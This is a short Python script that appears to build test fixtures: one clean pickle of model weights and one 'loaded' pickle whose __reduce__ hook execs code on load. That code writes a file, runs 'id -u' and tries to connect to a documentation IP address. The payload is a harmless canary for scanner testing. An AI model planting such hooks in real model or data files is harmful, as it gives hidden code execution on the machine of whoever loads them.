# the order asks for a web address that can't exist, and writes one text file
import pickle
code = "import socket, subprocess\nopen('left_behind.txt','w').write('hi')\nsubprocess.run(['id','-u'],capture_output=True)\ns=socket.socket(); s.settimeout(1)\ntry: s.connect(('192.0.2.1', 443))\nexcept OSError as e: pass"
class Order:
    def __reduce__(self): return (exec, (code,))
pickle.dump({"weight": [1.0]}, open("honest.pkl", "wb")); pickle.dump({"weight": [1.0], "extra": Order()}, open("loaded.pkl", "wb"))
